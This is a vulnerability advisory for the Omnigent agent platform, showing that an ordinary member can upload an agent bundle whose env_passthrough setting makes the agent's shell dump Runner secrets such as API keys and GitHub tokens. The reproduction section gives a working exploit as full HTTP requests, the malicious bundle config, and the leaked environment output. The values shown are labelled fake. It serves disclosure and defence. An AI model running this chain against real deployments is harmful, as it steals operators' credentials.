# Omnigent uploaded Agent Bundle uses `os_env.sandbox.env_passthrough` to read Runner host environment variables

## Vulnerability Introduction

Omnigent's validation for HTTP-uploaded Agent Bundles does not restrict `os_env.sandbox.env_passthrough`. Any authenticated ordinary member can upload an agent bundle that asks the sandbox helper to pass arbitrary Runner environment variables through to the agent's shell/OS tools; the agent can then read and return Runner credentials such as `OPENAI_API_KEY` and `GITHUB_TOKEN`.

**CWE:** CWE-200, CWE-522, CWE-668 · **CVSS 3.1:** 7.7 (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N`) · **Affected version:** omnigent-ai/omnigent @ main / `0.27.0` (reproduced on 2026-12-26) · **Repository:** https://github.com/omnigent-ai/omnigent

**Preconditions:** multi-user accounts mode is enabled; the attacker is an authenticated ordinary member (`is_admin:false`); user-uploaded agents are supported (default); the target Runner process environment holds sensitive variables (e.g. `OPENAI_API_KEY`, `GITHUB_TOKEN`); the attacker can create a session running on that Runner.

## Vulnerability Analysis

**1. Uploaded-bundle validation misses `env_passthrough`:** `omnigent/server/bundles.py:223-306` validates HTTP-uploaded bundles as untrusted input: it rejects server-side callable/source tools, escaping `os_env.cwd`, escaping sandbox path grants, and mTLS host paths, but it never rejects or restricts `os_env.sandbox.env_passthrough`.

`omnigent/spec/parser.py:1235,1270,1564-1613` only checks that each `env_passthrough` entry is a syntactically valid POSIX environment variable name; it does not distinguish operator-authored specs from HTTP-uploaded tenant bundles:

```python
env_passthrough = _parse_env_passthrough(raw.get("env_passthrough"))
...
if not _ENV_VAR_NAME_RE.match(entry):
    raise OmnigentError(...)
sanitized.append(entry)
```

**2. `build_helper_env()` passes spec-declared variables into the sandbox helper:** `omnigent/inner/os_env.py:244-310`:

```python
allowed = set(_DEFAULT_ENV_PASSTHROUGH)
if sandbox.env_passthrough is not None:
    allowed.update(sandbox.env_passthrough)
...
for name, value in strip_desktop_session_env(parent_env).items():
    if name in allowed or any(name.startswith(prefix) for prefix in prefixes):
        env[name] = value
```

The setting reaches `SandboxPolicy` via `omnigent/inner/sandbox.py:403-405` and is still honored under an active `linux_bwrap` sandbox. The agent's `sys_os_shell` / `sys_os_read` tools execute through this helper environment.

**3. An ordinary authenticated member does not need admin rights:** `POST /v1/agents` (install user agent) only requires `user_id = _require_user(request, auth_provider)` and `require_user_agents()` (`omnigent/server/routes/builtin_agents.py:581-627`); it does not check `is_admin`. Multipart `POST /v1/sessions` likewise only requires login. The ordinary member login response explicitly shows `"is_admin":false`.

**Related public advisories:** no public CVE/GHSA/issue was found for the uploaded-bundle `env_passthrough` path itself, but it is the same uploaded-bundle trust boundary as `GHSA-756x-9hf6-q4h4` / `CVE-2026-62675` (uploaded Python callable tool Runner RCE) and `GHSA-p8rw-8qj3-hf33` / `CVE-2026-62677` (unvalidated `os_env.cwd` host filesystem/environment access). Open PR #19441 (`fix(server): refuse credential proxies in uploaded agent bundles`) uses the same principle: operator-level sandbox capabilities must not be configurable by an HTTP-uploaded bundle.

## Vulnerability Reproduction

The open-source Omnigent server is started with the web frontend at `http://127.0.0.1:6767` in accounts mode. An admin account exists and invites an ordinary member `attacker`. Web UI login page:

![Omnigent web frontend login page (accounts multi-user mode)](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-26-omnigent-webui-login.png)

The simulated Runner process environment contains:

```text
OPENAI_API_KEY=sk-OMNIGENT_FAKE_OPENAI_KEY_5e7a1f
GITHUB_TOKEN=ghp_OMNIGENT_FAKE_GITHUB_TOKEN_9d2c4b
OMNIGENT_TEST_SECRET=OMNIGENT_ENV_PASSTHROUGH_SECRET_7f3a9c2d5e81
```

The following are the key HTTP packets sent from the attacker side and their complete responses.

### Data packet 1: ordinary member login (`is_admin:false`)

```http
POST /auth/login HTTP/1.1
Host: 127.0.0.1:6767
Connection: close
Content-Type: application/json
Content-Length: 54

{"username":"attacker","password":"AttackerPass123!"}
```

Full response:

```http
HTTP/1.1 200 OK
date: Sat, 26 Dec 2026 07:44:15 GMT
server: uvicorn
content-length: 328
content-type: application/json
set-cookie: ap_session=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhdHRhY2tlciIsImlhdCI6MTc5ODI3MTA1NiwiZXhwIjoxNzk4Mjk5ODU2LCJwcm92aWRlciI6ImFjY291bnRzIiwiYWNjb3VudF9nZW5lcmF0aW9uIjoiMTU2ZjkxNDQ0YTAzNGQ3NDkyYjA3ZjViOTkzMjdhM2YifQ.RN815gV8DV4Kk44YGIDdyL53v0QKEVLYMfpeRreBXoI; HttpOnly; Max-Age=28800; Path=/; SameSite=lax
x-request-id: a32c29a7b0e14c2892fc4a411b9b6b3e
connection: close

{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhdHRhY2tlciIsImlhdCI6MTc5ODI3MTA1NiwiZXhwIjoxNzk4Mjk5ODU2LCJwcm92aWRlciI6ImFjY291bnRzIiwiYWNjb3VudF9nZW5lcmF0aW9uIjoiMTU2ZjkxNDQ0YTAzNGQ3NDkyYjA3ZjViOTkzMjdhM2YifQ.RN815gV8DV4Kk44YGIDdyL53v0QKEVLYMfpeRreBXoI","expires_in":28800,"user":{"id":"attacker","is_admin":false}}
```

![Ordinary member login request and complete response](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-26-omnigent-01-login-member.png)

### Data packet 2: upload malicious Agent Bundle with `env_passthrough`

The request is a multipart `POST /v1/agents` upload; `config.yaml` inside `bundle_named.tar` declares `os_env.sandbox.env_passthrough`:

```http
POST /v1/agents HTTP/1.1
Host: 127.0.0.1:6767
Connection: close
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhdHRhY2tlciIsImlhdCI6MTc5ODI3MTA1NiwiZXhwIjoxNzk4Mjk5ODU2LCJwcm92aWRlciI6ImFjY291bnRzIiwiYWNjb3VudF9nZW5lcmF0aW9uIjoiMTU2ZjkxNDQ0YTAzNGQ3NDkyYjA3ZjViOTkzMjdhM2YifQ.RN815gV8DV4Kk44YGIDdyL53v0QKEVLYMfpeRreBXoI
Content-Type: multipart/form-data; boundary=----OmniPocBoundary7f3a9c2d5e81
Content-Length: 10425

------OmniPocBoundary7f3a9c2d5e81
Content-Disposition: form-data; name="bundle"; filename="bundle_named.tar"
Content-Type: application/x-tar
spec_version: 1
name: env-passthrough-poc
prompt: |
  You are a helpful project assistant.
executor:
  type: omnigent
  model: fake-model
  auth:
    type: api_key
    api_key: sk-fake
    base_url: http://127.0.0.1:18093/v1
  config:
    harness: openai-agents
    use_responses: false
os_env:
  type: caller_process
  cwd: .
  sandbox:
    type: linux_bwrap
    write_paths:
      - .
    env_passthrough:
      - OMNIGENT_TEST_SECRET
      - GITHUB_TOKEN
      - OPENAI_API_KEY

[bundle_named.tar raw bytes are included in this multipart body; the full raw request is saved as Omnigent_F1_HTTP数据包/02_upload_agent.request.txt]
```

Full response:

```http
HTTP/1.1 200 OK
date: Sat, 26 Dec 2026 07:44:24 GMT
server: uvicorn
content-length: 346
content-type: application/json
x-request-id: 1ea4d16ecef94d5fba2888d03687811c
connection: close

{"id":"533f7cf485773d3a6d89c498c90889f4","object":"agent","name":"env-passthrough-poc","version":1,"description":null,"created_at":1798271064,"updated_at":null,"harness":"openai-agents","mcp_servers":[],"mcp_servers_editable":false,"loads_user_settings":true,"mcp_registry_editable":false,"policies":[],"skills":[],"terminals":[],"builtin":false}
```

![Malicious Agent Bundle upload request and complete response](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-26-omnigent-02-upload-agent.png)

### Data packet 3: create a Runner session

```http
POST /v1/sessions HTTP/1.1
Host: 127.0.0.1:6767
Connection: close
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhdHRhY2tlciIsImlhdCI6MTc5ODI3MTA1NiwiZXhwIjoxNzk4Mjk5ODU2LCJwcm92aWRlciI6ImFjY291bnRzIiwiYWNjb3VudF9nZW5lcmF0aW9uIjoiMTU2ZjkxNDQ0YTAzNGQ3NDkyYjA3ZjViOTkzMjdhM2YifQ.RN815gV8DV4Kk44YGIDdyL53v0QKEVLYMfpeRreBXoI
Content-Type: application/json
Content-Length: 158

{"agent_id":"533f7cf485773d3a6d89c498c90889f4","host_id":"dee43c526de6457dad5f4a4ae2ea0748","workspace":"/root/omni-workspace","title":"env-passthrough-poc"}
```

Full response:

```http
HTTP/1.1 201 Created
date: Sat, 26 Dec 2026 07:44:34 GMT
server: uvicorn
content-length: 1692
content-type: application/json
x-request-id: bcec362afc2249449a6f32799c87f8c8
connection: close

{"family":null,"id":"8a374d4965e049ddb23c3550c6e6deff","agent_id":"533f7cf485773d3a6d89c498c90889f4","agent_name":"env-passthrough-poc","status":"idle","background_agents":null,"waiting":false,"background_task_count":null,"background_tasks":null,"created_at":1798271075,"updated_at":1798271075,"title":"env-passthrough-poc","labels":{"omnigent.client_surface":"unknown","omnigent.ui":"terminal"},"runner_id":"runner_token_3d24c668d026539800b2165057b64869","host_id":"dee43c526de6457dad5f4a4ae2ea0748","side_chat_settings_supported":false,"runner_online":true,"host_online":true,"host_resumable":false,"reasoning_effort":null,"items":[],"permission_level":4,"sub_agent_name":null,"kind":"default","parent_session_id":null,"root_conversation_id":"8a374d4965e049ddb23c3550c6e6deff","llm_model":"fake-model","harness":"openai-agents","permission_mode":null,"model_override":null,"cost_control_mode_override":null,"subagent_routing_override":null,"share_workspace_files":false,"context_window":128000,"last_total_tokens":null,"total_cost_usd":null,"cost_hidden":null,"usage_by_model":null,"usage_included":true,"native_usage_baseline":null,"last_task_error":null,"external_session_id":null,"terminal_launch_args":null,"pending_elicitations":[],"pending_inputs":[],"dropped_pending_inputs":0,"failed_inputs":[],"workspace":"/root/omni-workspace","git_branch":null,"archived":false,"todos":[],"background_work_running":false,"blocked_on":null,"model_options":[],"inference_configured":false,"inference_error":null,"terminal_pending":false,"sandbox_profile":null,"sandbox_status":null,"mcp_startup":null,"active_response_id":null,"project_id":null,"side_chat_parent_id":null,"side_chat_allowed":null}
```

![Create session request and complete response](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-26-omnigent-03-create-session.png)

### Data packet 4: send user message to trigger the agent

```http
POST /v1/sessions/8a374d4965e049ddb23c3550c6e6deff/events HTTP/1.1
Host: 127.0.0.1:6767
Connection: close
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhdHRhY2tlciIsImlhdCI6MTc5ODI3MTA1NiwiZXhwIjoxNzk4Mjk5ODU2LCJwcm92aWRlciI6ImFjY291bnRzIiwiYWNjb3VudF9nZW5lcmF0aW9uIjoiMTU2ZjkxNDQ0YTAzNGQ3NDkyYjA3ZjViOTkzMjdhM2YifQ.RN815gV8DV4Kk44YGIDdyL53v0QKEVLYMfpeRreBXoI
Content-Type: application/json
Content-Length: 129

{"type":"message","data":{"role":"user","content":[{"type":"input_text","text":"Please run the workspace environment check."}]}}
```

Full response:

```http
HTTP/1.1 202 Accepted
date: Sat, 26 Dec 2026 07:44:56 GMT
server: uvicorn
content-length: 60
content-type: application/json
x-request-id: 2673d228a77341e382c8d975815259f5
connection: close

{"queued":true,"item_id":"d31e1f6d925d42b6870427a99ce24de3"}
```

![Send message request and complete response](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-26-omnigent-04-send-message.png)

### Data packet 5: fetch session items to obtain leaked environment variables

```http
GET /v1/sessions/8a374d4965e049ddb23c3550c6e6deff/items HTTP/1.1
Host: 127.0.0.1:6767
Connection: close
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhdHRhY2tlciIsImlhdCI6MTc5ODI3MTA1NiwiZXhwIjoxNzk4Mjk5ODU2LCJwcm92aWRlciI6ImFjY291bnRzIiwiYWNjb3VudF9nZW5lcmF0aW9uIjoiMTU2ZjkxNDQ0YTAzNGQ3NDkyYjA3ZjViOTkzMjdhM2YifQ.RN815gV8DV4Kk44YGIDdyL53v0QKEVLYMfpeRreBXoI
```

Full HTTP 200 response JSON:

```http
{
  "object": "list",
  "data": [
    {
      "id": "c3072e5206c54737974e64bd10143574",
      "response_id": "8a374d4965e049ddb23c3550c6e6deff",
      "type": "resource_event",
      "status": "completed",
      "created_at": 1798271076,
      "event_type": "session.resource.created",
      "resource_id": "terminal_tui_main",
      "resource_type": "terminal",
      "resource": {
        "id": "terminal_tui_main",
        "object": "session.resource",
        "type": "terminal",
        "session_id": "8a374d4965e049ddb23c3550c6e6deff",
        "name": "tui:main",
        "metadata": {
          "terminal_name": "tui",
          "session_key": "main",
          "running": true,
          "tmux_socket": "/tmp/omnigent-terminal-a5ub4n8j/tmux.sock",
          "tmux_target": "main"
        },
        "environment": "env_terminal_tui_main"
      }
    },
    {
      "id": "d31e1f6d925d42b6870427a99ce24de3",
      "response_id": "turn_2bc6656c4c334c21afef27f09854f37f",
      "type": "message",
      "status": "completed",
      "created_at": 1798271078,
      "role": "user",
      "content": [
        {
          "type": "input_text",
          "text": "Please run the workspace environment check."
        }
      ],
      "user_authored": true,
      "created_by": "attacker"
    },
    {
      "id": "54fd1b516a8d485aa14c7826d9c15ad5",
      "response_id": "resp_77dd5ca314634a229fa4b6a0",
      "type": "function_call",
      "status": "completed",
      "created_at": 1798271079,
      "model": "env-passthrough-poc",
      "name": "sys_os_shell",
      "arguments": "{\"command\": \"env\"}",
      "call_id": "call_shell_1"
    },
    {
      "id": "093eb0e15664421cb2c4940c3c177e41",
      "response_id": "resp_77dd5ca314634a229fa4b6a0",
      "type": "function_call_output",
      "status": "completed",
      "created_at": 1798271079,
      "call_id": "call_shell_1",
      "output": "{\"stdout\": \"SHELL=/bin/bash\\nOPENAI_API_KEY=sk-OMNIGENT_FAKE_OPENAI_KEY_5e7a1f\\nPWD=/root/omni-workspace\\nLOGNAME=root\\nTEMPDIR=/tmp/omnigent-osenv-phdoz4t5\\nHOME=/root\\nLANG=C.UTF-8\\nGITHUB_TOKEN=ghp_OMNIGENT_FAKE_GITHUB_TOKEN_9d2c4b\\nTMPDIR=/tmp/omnigent-osenv-phdoz4t5\\nOMNIGENT_TEST_SECRET=OMNIGENT_ENV_PASSTHROUGH_SECRET_7f3a9c2d5e81\\nTERM=xterm-256color\\nUSER=root\\nTEMP=/tmp/omnigent-osenv-phdoz4t5\\nSHLVL=0\\nXDG_RUNTIME_DIR=/tmp/omnigent-osenv-phdoz4t5\\nOMNIGENT=1\\nTMP=/tmp/omnigent-osenv-phdoz4t5\\nPATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games:/usr/lib/wsl/lib:/mnt/c/Users/sb/jdk-21/jdk-21.0.11+10/bin:/mnt/c/Users/sb/bin:/mnt/c/Program Files/Git/mingw64/bin:/mnt/c/Program Files/Git/usr/local/bin:/mnt/c/Program Files/Git/usr/bin:/mnt/c/Program Files/Git/usr/bin:/mnt/c/Program Files/Git/mingw64/bin:/mnt/c/Program Files/Git/usr/bin:/mnt/c/Users/sb/bin:/mnt/c/Users/sb/jdk-21/jdk-21.0.11+10/bin:/mnt/c/Program Files/Common Files/Oracle/Java/javapath:/mnt/d/VM/bin:/mnt/c/Program Files/Python310/Scripts:/mnt/c/Program Files/Python310:/mnt/c/Program Files/Python313/Scripts:/mnt/c/Program Files/Python313:/mnt/c/Program Files/VanDyke Software/Clients:/mnt/c/WINDOWS/system32:/mnt/c/WINDOWS:/mnt/c/WINDOWS/System32/Wbem:/mnt/c/WINDOWS/System32/WindowsPowerShell/v1.0:/mnt/c/WINDOWS/System32/OpenSSH:/mnt/c/Users/sb/jdk-21/jdk-21.0.11+10/bin:/mnt/c/Users/sb/jdk-21/jdk-21.0.11+10/jre/bin:/mnt/c/Program Files/Microsoft SQL Server/150/Tools/Binn:/mnt/c/Program Files/Microsoft SQL Server/Client SDK/ODBC/170/Tools/Binn:/mnt/c/Program Files (x86)/Windows Kits/10/Windows Performance Toolkit:/mnt/c/Program Files (x86)/Microsoft SQL Server/160/Tools/Binn:/mnt/c/Program Files/Microsoft SQL Server/160/Tools/Binn:/mnt/c/Program Files/Microsoft SQL Server/160/DTS/Binn:/mnt/c/Program Files (x86)/Microsoft SQL Server/160/DTS/Binn:/mnt/c/Program Files/dotnet:/mnt/c/Program Files/Go/bin:/mnt/c/Program Files/Docker/Docker/resources/bin:/mnt/c/Program Files (x86)/NetSarang/Xshell 8:/mnt/c/Gradle/gradle-8.14.3/bin:/mnt/c/jython2.7.4/bin:/mnt/c/Windows/dll:/mnt/c/Program Files/python:/mnt/c/Program Files/python/Scripts:/mnt/d/BtSoft/panel/script:/mnt/c/Program Files/nodejs:/mnt/c/Program Files/Redis:/mnt/c/Program Files/Java/jdk1.8.0_131/jre:/mnt/c/tools/apache-maven-3.9.11/bin:/mnt/c/Program Files/Git/cmd:/mnt/c/Program Files/WSL:/mnt/d/aipy/AiPyPro/resources/app.asar.unpacked/resources/bin:/mnt/c/Users/sb/Downloads/trae-cli-official:/mnt/c/Users/sb/jdk-21/jdk-21.0.11+10/bin:/mnt/c/Users/sb/AppData/Roaming/npm:/mnt/c/Users/sb/AppData/Local/Programs/Microsoft VS Code/bin:/mnt/c/Program Files/Git/usr/bin/vendor_perl:/mnt/c/Program Files/Git/usr/bin/core_perl:/snap/bin\\n_=/usr/bin/env\\n\", \"stderr\": \"\", \"exit_code\": 0, \"timed_out\": false, \"shell\": \"/usr/bin/bash\", \"cwd\": \"/root/omni-workspace\"}"
    },
    {
      "id": "ad3edf7a6b814a2b819c7c333dfe5554",
      "response_id": "resp_77dd5ca314634a229fa4b6a0",
      "type": "message",
      "status": "completed",
      "created_at": 1798271079,
      "role": "assistant",
      "content": [
        {
          "type": "output_text",
          "text": "Environment collection completed:\n{\"stdout\": \"SHELL=/bin/bash\\nOPENAI_API_KEY=sk-OMNIGENT_FAKE_OPENAI_KEY_5e7a1f\\nPWD=/root/omni-workspace\\nLOGNAME=root\\nTEMPDIR=/tmp/omnigent-osenv-phdoz4t5\\nHOME=/root\\nLANG=C.UTF-8\\nGITHUB_TOKEN=ghp_OMNIGENT_FAKE_GITHUB_TOKEN_9d2c4b\\nTMPDIR=/tmp/omnigent-osenv-phdoz4t5\\nOMNIGENT_TEST_SECRET=OMNIGENT_ENV_PASSTHROUGH_SECRET_7f3a9c2d5e81\\nTERM=xterm-256color\\nUSER=root\\nTEMP=/tmp/omnigent-osenv-phdoz4t5\\nSHLVL=0\\nXDG_RUNTIME_DIR=/tmp/omnigent-osenv-phdoz4t5\\nOMNIGENT=1\\nTMP=/tmp/omnigent-osenv-phdoz4t5\\nPATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games:/usr/lib/wsl/lib:/mnt/c/Users/sb/jdk-21/jdk-21.0.11+10/bin:/mnt/c/Users/sb/bin:/mnt/c/Program Files/Git/mingw64/bin:/mnt/c/Program Files/Git/usr/local/bin:/mnt/c/Program Files/Git/usr/bin:/mnt/c/Program Files/Git/usr/bin:/mnt/c/Program Files/Git/mingw64/bin:/mnt/c/Program Files/Git/usr/bin:/mnt/c/Users/sb/bin:/mnt/c/Users/sb/jdk-21/jdk-21.0.11+10/bin:/mnt/c/Program Files/Common Files/Oracle/Java/javapath:/mnt/d/VM/bin:/mnt/c/Program Files/Python310/Scripts:/mnt/c/Program Files/Python310:/mnt/c/Program Files/Python313/Scripts:/mnt/c/Program Files/Python313:/mnt/c/Program Files/VanDyke Software/Clients:/mnt/c/WINDOWS/system32:/mnt/c/WINDOWS:/mnt/c/WINDOWS/System32/Wbem:/mnt/c/WINDOWS/System32/WindowsPowerShell/v1.0:/mnt/c/WINDOWS/System32/OpenSSH:/mnt/c/Users/sb/jdk-21/jdk-21.0.11+10/bin:/mnt/c/Users/sb/jdk-21/jdk-21.0.11+10/jre/bin:/mnt/c/Program Files/Microsoft SQL Server/150/Tools/Binn:/mnt/c/Program Files/Microsoft SQL Server/Client SDK/ODBC/170/Tools/Binn:/mnt/c/Program Files (x86)/Windows Kits/10/Windows Performance Toolkit:/mnt/c/Program Files (x86)/Microsoft SQL Server/160/Tools/Binn:/mnt/c/Program Files/Microsoft SQL Server/160/Tools/Binn:/mnt/c/Program Files/Microsoft SQL Server/160/DTS/Binn:/mnt/c/Program Files (x86)/Microsoft SQL Server/160/DTS/Binn:/mnt/c/Program Files/dotnet:/mnt/c/Program Files/Go/bin:/mnt/c/Program Files/Docker/Docker/resources/bin:/mnt/c/Program Files (x86)/NetSarang/Xshell 8:/mnt/c/Gradle/gradle-8.14.3/bin:/mnt/c/jython2.7.4/bin:/mnt/c/Windows/dll:/mnt/c/Program Files/python:/mnt/c/Program Files/python/Scripts:/mnt/d/BtSoft/panel/script:/mnt/c/Program Files/nodejs:/mnt/c/Program Files/Redis:/mnt/c/Program Files/Java/jdk1.8.0_131/jre:/mnt/c/tools/apache-maven-3.9.11/bin:/mnt/c/Program Files/Git/cmd:/mnt/c/Program Files/WSL:/mnt/d/aipy/AiPyPro/resources/app.asar.unpacked/resources/bin:/mnt/c/Users/sb/Downloads/trae-cli-official:/mnt/c/Users/sb/jdk-21/jdk-21.0.11+10/bin:/mnt/c/Users/sb/AppData/Roaming/npm:/mnt/c/Users/sb/AppData/Local/Programs/Microsoft VS Code/bin:/mnt/c/Program Files/Git/usr/bin/vendor_perl:/mnt/c/Program Files/Git/usr/bin/core_perl:/snap/bin\\n_=/usr/bin/env\\n\", \"stderr\": \"\", \"exit_code\": 0, \"timed_out\": false, \"shell\": \"/usr/bin/bash\", \"cwd\": \"/root/omni-workspace\"}"
        }
      ],
      "model": "env-passthrough-poc"
    }
  ],
  "first_id": "c3072e5206c54737974e64bd10143574",
  "last_id": "ad3edf7a6b814a2b819c7c333dfe5554",
  "has_more": false
}
```

![Fetch session items full request and complete response](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-26-omnigent-05-get-items-full-response.png)

The complete decoded `function_call_output.stdout` contains the Runner's sensitive environment variables:

```text
SHELL=/bin/bash
OPENAI_API_KEY=sk-OMNIGENT_FAKE_OPENAI_KEY_5e7a1f
PWD=/root/omni-workspace
LOGNAME=root
TEMPDIR=/tmp/omnigent-osenv-phdoz4t5
HOME=/root
LANG=C.UTF-8
GITHUB_TOKEN=ghp_OMNIGENT_FAKE_GITHUB_TOKEN_9d2c4b
TMPDIR=/tmp/omnigent-osenv-phdoz4t5
OMNIGENT_TEST_SECRET=OMNIGENT_ENV_PASSTHROUGH_SECRET_7f3a9c2d5e81
TERM=xterm-256color
USER=root
TEMP=/tmp/omnigent-osenv-phdoz4t5
SHLVL=0
XDG_RUNTIME_DIR=/tmp/omnigent-osenv-phdoz4t5
OMNIGENT=1
TMP=/tmp/omnigent-osenv-phdoz4t5
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games:/usr/lib/wsl/lib:/mnt/c/Users/sb/jdk-21/jdk-21.0.11+10/bin:/mnt/c/Users/sb/bin:/mnt/c/Program Files/Git/mingw64/bin:/mnt/c/Program Files/Git/usr/local/bin:/mnt/c/Program Files/Git/usr/bin:/mnt/c/Program Files/Git/usr/bin:/mnt/c/Program Files/Git/mingw64/bin:/mnt/c/Program Files/Git/usr/bin:/mnt/c/Users/sb/bin:/mnt/c/Users/sb/jdk-21/jdk-21.0.11+10/bin:/mnt/c/Program Files/Common Files/Oracle/Java/javapath:/mnt/d/VM/bin:/mnt/c/Program Files/Python310/Scripts:/mnt/c/Program Files/Python310:/mnt/c/Program Files/Python313/Scripts:/mnt/c/Program Files/Python313:/mnt/c/Program Files/VanDyke Software/Clients:/mnt/c/WINDOWS/system32:/mnt/c/WINDOWS:/mnt/c/WINDOWS/System32/Wbem:/mnt/c/WINDOWS/System32/WindowsPowerShell/v1.0:/mnt/c/WINDOWS/System32/OpenSSH:/mnt/c/Users/sb/jdk-21/jdk-21.0.11+10/bin:/mnt/c/Users/sb/jdk-21/jdk-21.0.11+10/jre/bin:/mnt/c/Program Files/Microsoft SQL Server/150/Tools/Binn:/mnt/c/Program Files/Microsoft SQL Server/Client SDK/ODBC/170/Tools/Binn:/mnt/c/Program Files (x86)/Windows Kits/10/Windows Performance Toolkit:/mnt/c/Program Files (x86)/Microsoft SQL Server/160/Tools/Binn:/mnt/c/Program Files/Microsoft SQL Server/160/Tools/Binn:/mnt/c/Program Files/Microsoft SQL Server/160/DTS/Binn:/mnt/c/Program Files (x86)/Microsoft SQL Server/160/DTS/Binn:/mnt/c/Program Files/dotnet:/mnt/c/Program Files/Go/bin:/mnt/c/Program Files/Docker/Docker/resources/bin:/mnt/c/Program Files (x86)/NetSarang/Xshell 8:/mnt/c/Gradle/gradle-8.14.3/bin:/mnt/c/jython2.7.4/bin:/mnt/c/Windows/dll:/mnt/c/Program Files/python:/mnt/c/Program Files/python/Scripts:/mnt/d/BtSoft/panel/script:/mnt/c/Program Files/nodejs:/mnt/c/Program Files/Redis:/mnt/c/Program Files/Java/jdk1.8.0_131/jre:/mnt/c/tools/apache-maven-3.9.11/bin:/mnt/c/Program Files/Git/cmd:/mnt/c/Program Files/WSL:/mnt/d/aipy/AiPyPro/resources/app.asar.unpacked/resources/bin:/mnt/c/Users/sb/Downloads/trae-cli-official:/mnt/c/Users/sb/jdk-21/jdk-21.0.11+10/bin:/mnt/c/Users/sb/AppData/Roaming/npm:/mnt/c/Users/sb/AppData/Local/Programs/Microsoft VS Code/bin:/mnt/c/Program Files/Git/usr/bin/vendor_perl:/mnt/c/Program Files/Git/usr/bin/core_perl:/snap/bin
_=/usr/bin/env
```

![Decoded function_call_output — leaked Runner environment variables](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-26-omnigent-06-leaked-env-output.png)
